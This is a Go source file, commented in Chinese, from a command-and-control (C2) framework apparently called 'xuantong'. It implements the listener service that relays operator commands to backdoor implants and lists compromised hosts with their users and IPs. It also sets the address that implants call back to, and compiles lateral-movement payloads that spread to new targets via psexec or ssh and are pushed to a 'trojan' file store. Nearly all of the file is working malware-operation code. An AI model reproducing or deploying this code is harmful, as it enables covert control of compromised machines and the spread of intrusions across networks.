// Package rpcserver 实现 ListenerWorkerService（C2 指令控制规范）：
// master 通过它中转命令、代取执行结果、触发后门编译、申请终端会话。
package rpcserver

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"strings"
	"sync"
	"time"

	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"
	"gorm.io/gorm"

	"xuantong/internal/httpworker/builder"
	"xuantong/internal/httpworker/hostmgr"
	"xuantong/internal/httpworker/httplisten"
	lateralmgr "xuantong/internal/httpworker/lateral"
	"xuantong/pkg/beacondp"
	"xuantong/pkg/model"
	"xuantong/pkg/taskredact"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/routes"
	"xuantong/sdk/sysinfo"
	"xuantong/sdk/util"
	"xuantong/sdk/workersdk"
)

// Server 是 ListenerWorkerService 的服务端。
type Server struct {
	pb.UnimplementedListenerWorkerServiceServer

	Name     string
	Protocol string
	Version  string
	Started  time.Time

	Hosts   *hostmgr.Manager
	Builder *builder.Builder
	// Lateral 是横向链路管理器；nil 表示本节点未启用横向链路。
	Lateral *lateralmgr.Manager

	// ToolLookup 判断编译工具链是否存在；为 nil 时使用 exec.LookPath。
	// 单独抽出便于菜单可用性测试注入。
	ToolLookup func(string) (string, error)

	// GenerateArtifact 供测试注入；为 nil 时走真实 Builder 编译。
	GenerateArtifact func(ctx context.Context, payload, osName, arch, operator string, options map[string]string) (*generatedArtifact, error)

	DB   *gorm.DB
	Logf func(path, msg string)

	// PublicAddr 是本节点对后门可见的地址
	PublicAddr string
	// Routes 是控制面随机路由（6 条）。GetStatus 动态组装 meta_json，
	// ModConfig 修改 PublicAddr 后下一次探活/添加节点即可拿到新地址。
	Routes []string

	// Persist 在公开地址变更后写回本地配置（装配层注入）。
	// 为 nil 时只改内存（测试装配）；返回错误表示落盘失败，调用方保留旧地址。
	Persist func(publicAddr string) error

	// HandshakeReporter 提供最近被拒绝的握手（可选）。
	//
	// 握手失败的后门不会留下主机记录，操作员在控制台只能看到「节点在线、
	// 主机不上线」。控制面实现把拒绝原因（时间戳越界、载荷证明不符等）
	// 放进探活详情的 handshake_rejects 字段，排障时可直接看到。
	HandshakeReporter interface {
		RecentHandshakeRejects() []httplisten.HandshakeReject
	}

	// cfgMu 保护 PublicAddr：ModConfig 写，GetStatus 读。
	// 不与 buildMu 合用——编译可能持续数分钟，探活不能被它拦住。
	cfgMu sync.RWMutex

	// buildMu 串行化编译：builder 的控制面/数据面字段在编译期间会被请求临时改写
	buildMu sync.Mutex

	// consoleOnce/consoleExec 是节点控制台执行器（每实例一份）。
	//
	// 不能用包级单例：命令闭包绑定的是构造它的那一个 *Server，同进程多实例
	// （测试或嵌入式装配）时会把命令打到别的节点对象上——对会改队列的
	// queue cancel 来说这是不能接受的。
	consoleOnce sync.Once
	consoleExec *workersdk.ConsoleExecutor

	// hostcmdOnce/hostcmd 是主机后门指令执行器（每实例一份）。
	// 与 console 同理不能用包级单例：指令闭包绑定的是构造它的 *Server。
	hostcmdOnce sync.Once
	hostcmd     *workersdk.HostCommandExecutor
}

// publicAddr 返回当前公开地址快照（并发安全）。
func (s *Server) publicAddr() string {
	s.cfgMu.RLock()
	defer s.cfgMu.RUnlock()
	return s.PublicAddr
}

func (s *Server) log(path, msg string) {
	if s.Logf != nil {
		s.Logf(path, msg)
	}
}

// GetStatus 返回节点状态（master 探活与添加节点时的身份/公开端点发现）。
func (s *Server) GetStatus(ctx context.Context, _ *pb.Empty) (*pb.WorkerStatus, error) {
	s.cfgMu.RLock()
	// 编译能力现算：运行期补装工具链后，探活一次即刷新声明。
	var features []string
	if s.builderCapable() {
		features = append(features, workersdk.FeatureBuilderV1)
	}
	// 控制台命令集与主机指令集随二进制编译进来，恒可用；help 均由执行器固定渲染。
	features = append(features, workersdk.FeatureConsoleV1)
	features = append(features, workersdk.FeatureHostCommandV1)
	if s.Lateral != nil {
		features = append(features, workersdk.FeatureLateralV1)
		// 数据面中转默认关闭：只有配置里显式启用 lateral.relay 才自述该特征，
		// 让 master 能据此判断叶子能否经本节点代拨数据面地址。
		if s.Lateral.RelayEnabled() {
			features = append(features, workersdk.FeatureLateralRelayV1)
		}
	}
	meta := workersdk.HttpMeta{
		PublicAddr: s.PublicAddr,
		Protocol:   "http/v1",
		Routes:     s.Routes,
		// 节点自述的行为特征：master 据此决定控制台是否展示对应入口。
		Features: features,
	}
	s.cfgMu.RUnlock()
	// 探活详情 = 系统信息 + 最近被拒的握手（有才带）。
	//
	// 后者是排障入口：握手失败的后门不会留下主机记录，目标机时钟偏差、
	// 载荷证明不符这类问题只能从这里看出来。
	detailJSON := sysinfo.DetailJSON()
	if s.HandshakeReporter != nil {
		if rejects := s.HandshakeReporter.RecentHandshakeRejects(); len(rejects) > 0 {
			var detail map[string]any
			if err := json.Unmarshal([]byte(detailJSON), &detail); err == nil {
				if detail == nil {
					detail = map[string]any{}
				}
				detail["handshake_rejects"] = rejects
				if merged, err := json.Marshal(detail); err == nil {
					detailJSON = string(merged)
				}
			}
		}
	}
	return &pb.WorkerStatus{
		Name:           s.Name,
		Kind:           workersdk.CapKindListener,
		Spec:           "http/v1",
		Version:        s.Version,
		HostCount:      int64(s.countOnline()),
		TaskCount:      int64(s.Hosts.TaskCount()),
		UptimeSeconds:  int64(time.Since(s.Started).Seconds()),
		DetailJson:     detailJSON,
		MetaJson:       workersdk.MarshalHttpMeta(meta),
		CapabilityJson: workersdk.BuiltinCapabilityJSON(workersdk.CapKindListener),
	}, nil
}

// ListHosts 返回本节点下全部上线主机。
func (s *Server) ListHosts(ctx context.Context, _ *pb.Empty) (*pb.HostList, error) {
	var hosts []model.HostInfo
	if err := s.DB.Order("alive_time desc").Find(&hosts).Error; err != nil {
		return nil, status.Error(codes.Internal, err.Error())
	}
	out := &pb.HostList{}
	for _, h := range hosts {
		out.Hosts = append(out.Hosts, s.toProto(h))
	}
	return out, nil
}

// 主机列表分页的边界值：缺省页大小与单页上限。
//
// 上限的作用是防止单次请求退化成整表拉取——那正是本方法要治的毛病。
const (
	defaultHostPageSize = 20
	maxHostPageSize     = 200
)

// ListHostsPaged 按需分页列举主机（可选方法）。
//
// 分页与过滤在节点侧完成，主机管理页只搬运当前页：
//   - 关键字用 SQL LIKE 收敛扫描范围，匹配本地 IP、出口 IP、主机名、账户与备注；
//   - 状态过滤依赖内存会话（在线判定无法用 SQL 表达），在 Go 侧二次过滤；
//   - 只对当页主机取完整行并走 toProto。
//
// 统计口径：all/online/offline 按**关键字过滤后**的集合给出，total 为关键字与
// 状态共同命中的条数（分页器总数）。
func (s *Server) ListHostsPaged(ctx context.Context, req *pb.ListHostsReq) (*pb.ListHostsRsp, error) {
	limit := int(req.GetLimit())
	if limit <= 0 {
		limit = defaultHostPageSize
	}
	if limit > maxHostPageSize {
		limit = maxHostPageSize
	}
	offset := req.GetOffset()
	if offset < 0 {
		offset = 0
	}
	keyword := strings.TrimSpace(req.GetKeyword())
	statusFilter := strings.TrimSpace(req.GetStatus())

	// 轻量扫描：只取判定在线所必需的列，避免把整表搬进内存。
	var rows []model.HostInfo
	q := s.DB.Model(&model.HostInfo{}).Select("id", "alive_time", "sleep_time", "jitter_percent")
	if keyword != "" {
		like := likePattern(keyword)
		q = q.Where(`local_ip LIKE ? ESCAPE '\' OR remote_ip LIKE ? ESCAPE '\'
			OR hostname LIKE ? ESCAPE '\' OR username LIKE ? ESCAPE '\' OR remark LIKE ? ESCAPE '\'`,
			like, like, like, like, like)
	}
	if err := q.Order("alive_time desc").Find(&rows).Error; err != nil {
		return nil, status.Error(codes.Internal, err.Error())
	}

	now := time.Now().Unix()
	online := int64(0)
	matched := make([]string, 0, len(rows))
	for _, r := range rows {
		on := s.hostOnline(r, now)
		if on {
			online++
		}
		switch statusFilter {
		case "online":
			if !on {
				continue
			}
		case "offline":
			if on {
				continue
			}
		}
		matched = append(matched, r.Id)
	}

	out := &pb.ListHostsRsp{
		Total:   int64(len(matched)),
		All:     int64(len(rows)),
		Online:  online,
		Offline: int64(len(rows)) - online,
	}
	if offset >= int64(len(matched)) {
		return out, nil
	}
	end := offset + int64(limit)
	if end > int64(len(matched)) {
		end = int64(len(matched))
	}
	pageIDs := matched[offset:end]

	var page []model.HostInfo
	if err := s.DB.Where("id IN ?", pageIDs).Find(&page).Error; err != nil {
		return nil, status.Error(codes.Internal, err.Error())
	}
	byID := make(map[string]model.HostInfo, len(page))
	for _, h := range page {
		byID[h.Id] = h
	}
	for _, id := range pageIDs {
		h, ok := byID[id]
		if !ok {
			continue
		}
		out.Hosts = append(out.Hosts, s.toProto(h))
	}
	return out, nil
}

// likePattern 把关键字转成 LIKE 模式，并把 LIKE 的通配符转义掉：
// 关键字里的 % 与 _ 应当按字面匹配，否则搜索框输入一个 % 就会命中全部主机。
func likePattern(keyword string) string {
	r := strings.NewReplacer(`\`, `\\`, `%`, `\%`, `_`, `\_`)
	return "%" + r.Replace(keyword) + "%"
}

// GetHostInfo 返回单台主机信息（含进程列表缓存）。
func (s *Server) GetHostInfo(ctx context.Context, req *pb.HostIdReq) (*pb.HostInfoMsg, error) {
	var h model.HostInfo
	if err := s.DB.Where("id=?", req.HostId).First(&h).Error; err != nil {
		return nil, status.Error(codes.NotFound, "主机不存在")
	}
	msg := s.toProto(h)
	// 进程缓存单独取：ListHosts 不查这一列，避免逐主机额外查询
	var proc model.HostInfoProc
	if err := s.DB.Where("id=?", req.HostId).First(&proc).Error; err == nil {
		msg.Process = proc.Process
		msg.ProcessJson = proc.ProcessJSON
		msg.ProcessAt = proc.ProcessAt
	}
	return msg, nil
}

// onlineGrace 返回该主机的在线余量：sleep + jitter + 60 秒。
// 口径与台账容量治理共用 model.HostInfo.OnlineGrace，避免两处漂移。
func (s *Server) onlineGrace(h model.HostInfo) int64 {
	return h.OnlineGrace()
}

// hostOnline 按最近心跳与 sleep/jitter 余量判定在线。
func (s *Server) hostOnline(h model.HostInfo, now int64) bool {
	last, ok := s.Hosts.AliveTime(h.Id)
	if !ok || last == 0 {
		// 会话不存在，或是从持久化表惰性恢复、还没收到过一次心跳：
		// 都不算在线。
		return false
	}
	return now-last <= s.onlineGrace(h)
}

func (s *Server) countOnline() int {
	if s.DB == nil {
		return 0
	}
	var hosts []model.HostInfo
	if err := s.DB.Select("id", "sleep_time", "jitter_percent").Find(&hosts).Error; err != nil {
		return 0
	}
	now := time.Now().Unix()
	n := 0
	for _, h := range hosts {
		if s.hostOnline(h, now) {
			n++
		}
	}
	return n
}

func (s *Server) toProto(h model.HostInfo) *pb.HostInfoMsg {
	now := time.Now().Unix()
	alive, ok := s.Hosts.AliveTime(h.Id)
	if ok && alive == 0 {
		// 惰性恢复的会话还没收到过心跳，按离线处理，并回退到库里的最后上线时间。
		ok = false
	}
	online := ok && now-alive <= s.onlineGrace(h)
	msg := &pb.HostInfoMsg{
		Id: h.Id, Hostname: h.Hostname, Username: h.Username,
		OsVersion: h.OsVersion, OsType: h.OsType, Cpu: h.Cpu,
		LocalIp: h.LocalIp, RemoteIp: h.RemoteIp, CodeType: h.CodeType,
		SleepTime: h.SleepTime, Remark: h.Remark, Online: online,
		CurrentProcess: h.CurrentProcess, Caps: h.Caps,
	}
	if ok {
		msg.AliveTime = alive
	} else {
		msg.AliveTime = h.AliveTime
	}
	if strings.TrimSpace(h.LateralJSON) != "" {
		var li pb.LateralInfo
		if err := json.Unmarshal([]byte(h.LateralJSON), &li); err == nil && li.LinkId != "" {
			msg.Lateral = &li
		}
	}
	return msg
}

// SendCommand 是命令中转：把操作员的指令排入该主机的任务队列，
// 后门下次心跳时取走。任务内容由调用方（master，或独立运行模式下直连本节点的
// 操作员客户端）按任务类型码拼好，本方法不解析也不改写。
func (s *Server) SendCommand(ctx context.Context, req *pb.SendCommandReq) (*pb.Ack, error) {
	if req.HostId == "" || req.Type == "" {
		return &pb.Ack{Ok: false, Message: "参数错误"}, nil
	}
	// 只读校验：活跃时间只能由后门心跳刷新，下命令不该让离线主机"变活"。
	var host model.HostInfo
	if s.DB == nil || s.DB.Select("id", "sleep_time", "jitter_percent").Where("id=?", req.HostId).Take(&host).Error != nil {
		return &pb.Ack{Ok: false, Message: "主机非存活"}, nil
	}
	if !s.hostOnline(host, time.Now().Unix()) {
		return &pb.Ack{Ok: false, Message: "主机非存活"}, nil
	}

	now := time.Now().Unix()
	task := hostmgr.Task{
		ID:       util.CreateUUID(),
		Type:     req.Type,
		Content:  req.Content,
		Operator: req.Operator,
		Time:     now,
		Token:    hostmgr.NewToken(),
	}

	// 先落任务日志，成功后再入队：结果按 (主机, 任务ID) 或令牌精确回写，
	// 没有日志行就意味着结果无处可写。此前是「先入队后落库」——落库失败时
	// 任务已在队列里，后门下次心跳照样取走执行，操作员却看到「下达失败」。
	logRec := model.TaskLog{
		Id:       task.ID,
		HostId:   req.HostId,
		Username: req.Operator,
		Type:     req.Type,
		// 落库的是脱敏副本：任务内容里的凭据段（0xA8/0xA5/0xA6/0xA3/0xB4/0xB3/0xB5）
		// 是对端节点铸造的一次性秘密（同时是那次数据面会话的加密密钥），
		// MUST NOT 明文躺在节点自己的库里。原文只在内存队列里——
		// 后门取任务走队列（hostmgr.Manager.Take），不读库。
		TaskContent: taskredact.StripCredentials(req.Type, req.Content),
		TaskTime:    now,
		Token:       task.Token,
	}
	if err := s.DB.Create(&logRec).Error; err != nil {
		s.log("/http_bind_worker/send", "写入任务日志错误！"+err.Error())
		return &pb.Ack{Ok: false, Message: "数据库写入失败"}, nil
	}
	if err := s.Hosts.Queue(req.HostId, task); err != nil {
		// 入队失败（节点任务队列已满 / 单主机内容体积超限）：保留刚写的任务日志行，
		// 把失败原因写进 result——操作员在主机「执行日志」窗口轮询 c2_task_log 时
		// 就能看到「任务队列已满」，刷新与换人查看都仍在。旧实现删掉这一行，
		// 拒绝只表现为一次瞬时提示，事后无从追溯。
		// 该行没有对应的内存任务（后门取任务只走队列），不会被取走执行。
		if updErr := s.DB.Model(&model.TaskLog{}).Where("id = ?", task.ID).
			Update("result", err.Error()).Error; updErr != nil {
			s.log("/http_bind_worker/send", "任务拒绝留痕失败！"+updErr.Error())
		}
		s.log("/http_bind_worker/send", "任务入队失败！"+err.Error())
		return &pb.Ack{Ok: false, Message: err.Error()}, nil
	}
	// 回传任务标识：任务日志的 UUID，调用方据此精确回查结果（additive 字段，旧 master 忽略）。
	return &pb.Ack{Ok: true, Message: "下达任务成功", TaskId: task.ID}, nil
}

// GetTaskResults 返回某主机的任务记录（含执行结果）。
//
// 过滤字段全部可选：task_id 精确匹配任务日志 UUID，type 匹配任务类型码，
// time_from/time_to 限定 Unix 秒区间（含端点），limit/offset 分片。
// 排序固定为 task_time 倒序、同秒按 id 倒序，保证分页不重不漏。
func (s *Server) GetTaskResults(ctx context.Context, req *pb.TaskQueryReq) (*pb.TaskResultList, error) {
	q := s.DB.Where("host_id=?", req.HostId)
	if id := strings.TrimSpace(req.TaskId); id != "" {
		q = q.Where("id=?", id)
	}
	if typ := strings.TrimSpace(req.Type); typ != "" {
		q = q.Where("type=?", typ)
	}
	if req.TimeFrom > 0 {
		q = q.Where("task_time>=?", req.TimeFrom)
	}
	if req.TimeTo > 0 {
		q = q.Where("task_time<=?", req.TimeTo)
	}
	q = q.Order("task_time desc, id desc")
	if req.Limit > 0 {
		q = q.Limit(int(req.Limit))
	}
	if req.Offset > 0 {
		q = q.Offset(int(req.Offset))
	}
	var logs []model.TaskLog
	if err := q.Find(&logs).Error; err != nil {
		return nil, status.Error(codes.Internal, err.Error())
	}
	out := &pb.TaskResultList{}
	for _, l := range logs {
		out.Results = append(out.Results, &pb.TaskResult{
			Id: l.Id, Type: l.Type, Content: l.TaskContent, Result: l.Result,
			Time: l.TaskTime, Username: l.Username,
		})
	}
	return out, nil
}

// GetFileDir 返回本节点侧缓存的目录列表（后门 0xA4 回报时写入）。
func (s *Server) GetFileDir(ctx context.Context, req *pb.HostDirReq) (*pb.HostDirRsp, error) {
	if req.HostId == "" || req.Path == "" {
		return &pb.HostDirRsp{Ok: false}, nil
	}
	var rec model.HostFileManager
	if err := s.DB.Where("id=?", req.HostId).Where("path=?", req.Path).Take(&rec).Error; err != nil {
		return &pb.HostDirRsp{Ok: false}, nil
	}
	return &pb.HostDirRsp{Ok: true, Path: rec.Path, Content: rec.Content}, nil
}

// ClearTaskResults 清空某主机的任务记录。
func (s *Server) ClearTaskResults(ctx context.Context, req *pb.HostIdReq) (*pb.Ack, error) {
	if err := s.DB.Where("host_id=?", req.HostId).Delete(&model.TaskLog{}).Error; err != nil {
		return &pb.Ack{Ok: false, Message: err.Error()}, nil
	}
	return &pb.Ack{Ok: true}, nil
}

// RemoveHost 移除主机：清在线状态、待发任务与目录缓存。
func (s *Server) RemoveHost(ctx context.Context, req *pb.HostIdReq) (*pb.Ack, error) {
	if s.Lateral != nil {
		s.Lateral.RevokeByHost(req.HostId)
	}
	if err := s.DB.Where("id=?", req.HostId).Delete(&model.HostInfo{}).Error; err != nil {
		return &pb.Ack{Ok: false, Message: err.Error()}, nil
	}
	s.DB.Where("host_id=?", req.HostId).Delete(&model.TaskLog{})
	s.DB.Where("id=?", req.HostId).Delete(&model.HostFileManager{})
	s.Hosts.Forget(req.HostId)
	return &pb.Ack{Ok: true}, nil
}

// SetHostRemark 设置主机备注。
func (s *Server) SetHostRemark(ctx context.Context, req *pb.SetHostRemarkReq) (*pb.Ack, error) {
	err := s.DB.Model(&model.HostInfo{}).Where("id=?", req.HostId).
		Update("remark", req.Remark).Error
	if err != nil {
		return &pb.Ack{Ok: false, Message: err.Error()}, nil
	}
	return &pb.Ack{Ok: true}, nil
}

// ModConfig 修改本节点对后门可见的公网地址。
// 先落盘再改内存：重启后地址不回退，之后生成的后门也按新地址回连
// （编译时由生成请求取快照写入模板）。
func (s *Server) ModConfig(ctx context.Context, req *pb.ModConfigReq) (*pb.Ack, error) {
	if req.PublicAddr == "" {
		return &pb.Ack{Ok: false, Message: "参数错误"}, nil
	}
	// 落盘与内存更新在同一把锁内：并发 ModConfig 不会出现"文件是 A、内存是 B"。
	// 落盘很轻（小 JSON 文件），短暂阻塞探活可接受。
	s.cfgMu.Lock()
	defer s.cfgMu.Unlock()
	if s.Persist != nil {
		if err := s.Persist(req.PublicAddr); err != nil {
			s.log("/http_bind_worker/modconfig", "保存公开地址失败！"+err.Error())
			return &pb.Ack{Ok: false, Message: "保存配置失败：" + err.Error()}, nil
		}
	}
	s.PublicAddr = req.PublicAddr
	return &pb.Ack{Ok: true}, nil
}

// fileTarget 是本次编译产物的落点（master 在请求里指定所选文件 worker）。
type fileTarget struct {
	name    string
	rpcAddr string
	meta    workersdk.FileMeta
}

// resolveFileTarget 解析请求携带的文件 worker 信息。
func resolveFileTarget(fileworker, rpcAddr, metaJSON string) (*fileTarget, error) {
	if rpcAddr == "" {
		return nil, fmt.Errorf("未指定文件管理节点（master 未解析到可用的 fileworker）")
	}
	return &fileTarget{name: fileworker, rpcAddr: rpcAddr, meta: workersdk.ParseFileMeta(metaJSON)}, nil
}

// lateralBeaconSalt 为每条横向链路派生独立的主机标识盐，避免叶子与父级
// 恰好同机时 beacon_id 相同、互相顶掉会话。叶子产物内固定此盐，重启后
// beacon_id 保持稳定。
func lateralBeaconSalt(linkID string) string {
	sum := sha256.Sum256([]byte("xt-lateral-beacon-salt|" + linkID))
	return hex.EncodeToString(sum[:16])
}

// CreateLateralLink 创建横向链路并编译叶子载荷（可选能力）。
//
// 编译走本节点 Builder：控制面沿用本节点地址/路由与 profile，数据面用
// master 指定的文件节点，传输层换成 link stream。产物经 push_grants 推
// 文件节点 trojan 分区；link_key 只嵌入产物，绝不回传。
func (s *Server) CreateLateralLink(ctx context.Context, req *pb.CreateLateralLinkReq) (*pb.CreateLateralLinkRsp, error) {
	if s.Lateral == nil {
		return nil, status.Error(codes.Unimplemented, "该节点未实现横向链路")
	}
	if s.Builder == nil && s.GenerateArtifact == nil {
		return &pb.CreateLateralLinkRsp{Ok: false, Message: "本节点未实现载荷编译"}, nil
	}
	if req.GetOs() == "" || req.GetArch() == "" {
		return &pb.CreateLateralLinkRsp{Ok: false, Message: "缺少叶子目标系统/架构"}, nil
	}
	technique, execOpt, err := validateLateralExec(req)
	if err != nil {
		return &pb.CreateLateralLinkRsp{Ok: false, Message: err.Error()}, nil
	}
	target, err := resolveFileTarget(req.GetFileworker(), req.GetFileRpcAddr(), req.GetFileMetaJson())
	if err != nil {
		return &pb.CreateLateralLinkRsp{Ok: false, Message: err.Error()}, nil
	}
	row, err := s.Lateral.Create(&lateralmgr.CreateRequest{
		ParentHostID: req.GetParentHostId(),
		LinkID:       req.GetLinkId(),
		Transport:    req.GetTransport(),
		Direction:    req.GetDirection(),
		TargetHost:   req.GetTargetHost(),
		PipeName:     req.GetPipeName(),
		Port:         req.GetPort(),
		LeafAddr:     req.GetLeafAddr(),
		OS:           req.GetOs(),
		Arch:         req.GetArch(),
		Technique:    technique,
		Operator:     req.GetOperator(),
		Remark:       req.GetRemark(),
	})
	if err != nil {
		return &pb.CreateLateralLinkRsp{Ok: false, Message: err.Error()}, nil
	}
	linkKey, err := s.Lateral.LeafKey(row.LinkId)
	if err != nil {
		_ = s.Lateral.Delete(row.LinkId)
		return &pb.CreateLateralLinkRsp{Ok: false, Message: err.Error()}, nil
	}
	pushRoute := target.meta.Routes[routes.IdxHTTPPush]
	grants := req.GetPushGrants()
	if grants.GetTrojanCredential() == "" || grants.GetBeaconAddr() == "" || pushRoute == "" {
		_ = s.Lateral.Delete(row.LinkId)
		return &pb.CreateLateralLinkRsp{Ok: false, Message: "master 未下发产物推送凭据/文件节点路由"}, nil
	}

	s.buildMu.Lock()
	defer s.buildMu.Unlock()
	var art *builder.Artifact
	if s.GenerateArtifact != nil {
		out, err := s.GenerateArtifact(ctx, "", req.GetOs(), req.GetArch(), req.GetOperator(), nil)
		if err != nil {
			_ = s.Lateral.Delete(row.LinkId)
			return &pb.CreateLateralLinkRsp{Ok: false, Message: "编译叶子载荷失败：" + err.Error()}, nil
		}
		art = &builder.Artifact{
			Filename: out.Filename, Path: out.Path, PayloadSalt: out.PayloadSalt,
		}
	} else {
		restoreControl := s.Builder.WithControlPlane(s.publicAddr())
		defer restoreControl()
		restoreData := s.Builder.WithDataPlane(target.meta.PublicAddrBeacon, target.meta.Routes, "")
		defer restoreData()
		restoreLateral := s.Builder.WithLateral(&builder.LateralOptions{
			LinkID: row.LinkId, LinkKey: linkKey, Transport: row.Transport,
			Direction: row.Direction, Address: row.LeafAddr, ConnectTimeout: 10, RetryInterval: 5,
			BeaconSalt: lateralBeaconSalt(row.LinkId), SelfDelete: execOpt.selfDelete,
		})
		defer restoreLateral()
		a, err := s.Builder.Beacons(builder.Options{OS: req.GetOs(), Arch: req.GetArch(), FileTransport: "ws"})
		if err != nil {
			_ = s.Lateral.Delete(row.LinkId)
			return &pb.CreateLateralLinkRsp{Ok: false, Message: "编译叶子载荷失败：" + err.Error()}, nil
		}
		art = a
	}
	defer os.Remove(art.Path)
	data, err := os.ReadFile(art.Path)
	if err != nil {
		_ = s.Lateral.Delete(row.LinkId)
		return &pb.CreateLateralLinkRsp{Ok: false, Message: "读取叶子载荷失败：" + err.Error()}, nil
	}
	sum := sha256.Sum256(data)
	pctx, pcancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer pcancel()
	key, err := beacondp.Push(pctx, beacondp.PushOptions{
		Addr: grants.GetBeaconAddr(), Route: pushRoute, Credential: grants.GetTrojanCredential(),
		Filename: art.Filename, Data: data,
		Extra: req.GetOperator() + "|" + req.GetArch() + "|" + art.PayloadSalt,
	})
	if err != nil {
		_ = s.Lateral.Delete(row.LinkId)
		return &pb.CreateLateralLinkRsp{Ok: false, Message: "推送叶子载荷失败：" + err.Error()}, nil
	}
	now := time.Now().Unix()
	_ = s.DB.Model(&model.LateralLink{}).Where("link_id=?", row.LinkId).Updates(map[string]any{
		"object_key": key, "filename": art.Filename, "sha256": hex.EncodeToString(sum[:]),
		"size_bytes": len(data), "updated_at": now,
	}).Error
	// 自动投递：同一份字节二次推送 temp 桶（凭据绑定 vb-lateral-<link_id>，
	// 父级经 0xB8 取走即删）。temp 凭据由 master 放在 push_grants 的
	// shellcode_credential 位（与注入分发同款复用，见 GeneratePayload）。
	tempKey := ""
	if technique != "manual" {
		if grants.GetShellcodeCredential() == "" {
			_ = s.Lateral.Delete(row.LinkId)
			return &pb.CreateLateralLinkRsp{Ok: false, Message: "master 未下发投递中转推送凭据"}, nil
		}
		landed, err := beacondp.Push(pctx, beacondp.PushOptions{
			Addr: grants.GetBeaconAddr(), Route: pushRoute, Credential: grants.GetShellcodeCredential(),
			Filename: art.Filename, Data: data,
		})
		if err != nil {
			_ = s.Lateral.Delete(row.LinkId)
			return &pb.CreateLateralLinkRsp{Ok: false, Message: "推送投递中转副本失败：" + err.Error()}, nil
		}
		tempKey = landed
	}
	s.log("/httpworker/lateral/create", "创建横向链路 "+row.LinkId+" 父级 "+row.ParentHostId)
	return &pb.CreateLateralLinkRsp{
		Ok: true, Message: "叶子载荷已生成并落文件节点",
		LinkId: row.LinkId, ObjectKey: key, Filename: art.Filename,
		SizeBytes: int64(len(data)), Sha256: hex.EncodeToString(sum[:]),
		ParentAddr: row.ParentAddr, LeafAddr: row.LeafAddr,
		Transport: row.Transport, Direction: row.Direction, State: row.State,
		TempObjectKey: tempKey,
	}, nil
}

// lateralExecOpt 是校验后的投递选项。
type lateralExecOpt struct {
	selfDelete bool
}

// validateLateralExec 校验 technique 平台矩阵与 exec_options。
// 矩阵：psexec = Windows 父级 + Windows 目标 + smb；ssh = Linux 父级 + Linux
// 目标 + tcp；manual 任意。返回归一后的 technique。
func validateLateralExec(req *pb.CreateLateralLinkReq) (string, lateralExecOpt, error) {
	technique := strings.ToLower(strings.TrimSpace(req.GetTechnique()))
	if technique == "" {
		technique = "manual"
	}
	var opt lateralExecOpt
	switch technique {
	case "manual":
		return technique, opt, nil
	case "psexec", "ssh":
	default:
		return "", opt, fmt.Errorf("不支持的投递技术：%s", technique)
	}
	// 平台与传输矩阵在请求里校验；父级在线与 caps 由 manager 复核。
	transport := strings.ToLower(strings.TrimSpace(req.GetTransport()))
	osName := strings.ToLower(strings.TrimSpace(req.GetOs()))
	if technique == "psexec" {
		if osName != "windows" || transport != "smb" {
			return "", opt, fmt.Errorf("psexec 仅支持 Windows 目标与 smb 传输")
		}
	} else {
		if osName != "linux" || transport != "tcp" {
			return "", opt, fmt.Errorf("ssh 仅支持 Linux 目标与 tcp 传输")
		}
	}
	eo := req.GetExecOptions()
	if eo != nil {
		switch strings.ToLower(strings.TrimSpace(eo.GetCleanup())) {
		case "", "full", "service", "none":
		default:
			return "", opt, fmt.Errorf("cleanup 取值非法：%s", eo.GetCleanup())
		}
		opt.selfDelete = eo.GetSelfDelete()
	}
	return technique, opt, nil
}

// RevokeLateralLink 撤销/删除链路（可选能力）。
func (s *Server) RevokeLateralLink(ctx context.Context, req *pb.LateralLinkReq) (*pb.Ack, error) {
	if s.Lateral == nil {
		return nil, status.Error(codes.Unimplemented, "该节点未实现横向链路")
	}
	if err := s.Lateral.Revoke(req.GetLinkId(), req.GetPurge()); err != nil {
		return &pb.Ack{Ok: false, Message: err.Error()}, nil
	}
	s.log("/httpworker/lateral/revoke", "撤销横向链路 "+req.GetLinkId())
	return &pb.Ack{Ok: true}, nil
}

// ListLateralLinks 列举链路（可选能力）。
func (s *Server) ListLateralLinks(ctx context.Context, req *pb.ListLateralLinksReq) (*pb.LateralLinkList, error) {
	if s.Lateral == nil {
		return nil, status.Error(codes.Unimplemented, "该节点未实现横向链路")
	}
	rows, err := s.Lateral.List(req.GetParentHostId(), req.GetState())
	if err != nil {
		return nil, status.Error(codes.Internal, err.Error())
	}
	out := &pb.LateralLinkList{Links: make([]*pb.LateralLinkMsg, 0, len(rows))}
	for _, r := range rows {
		out.Links = append(out.Links, &pb.LateralLinkMsg{
			LinkId: r.LinkId, ParentHostId: r.ParentHostId, ChildHostId: r.ChildHostId,
			Transport: r.Transport, Direction: r.Direction, ParentAddr: r.ParentAddr,
			LeafAddr: r.LeafAddr, Technique: r.Technique, State: r.State, Depth: int32(r.Depth),
			Remark: r.Remark, LastError: r.LastError, CreatedAt: r.CreatedAt, UpdatedAt: r.UpdatedAt,
			ObjectKey: r.ObjectKey, Filename: r.Filename, Sha256: r.Sha256, SizeBytes: r.SizeBytes,
		})
	}
	return out, nil
}

// GetLateralTask 返回 0xB6 内容（可选能力）。
func (s *Server) GetLateralTask(ctx context.Context, req *pb.LateralLinkReq) (*pb.LateralTaskRsp, error) {
	if s.Lateral == nil {
		return nil, status.Error(codes.Unimplemented, "该节点未实现横向链路")
	}
	content, err := s.Lateral.GetTask(req.GetLinkId())
	if err != nil {
		return &pb.LateralTaskRsp{Ok: false, Message: err.Error(), LinkId: req.GetLinkId()}, nil
	}
	return &pb.LateralTaskRsp{Ok: true, LinkId: req.GetLinkId(), Content: content}, nil
}

// 旧生成方法（GenerateTrojan / GenerateShellcode）已移除：
// 载荷生成只经 GeneratePayload 一条路径（见 payload.go）。
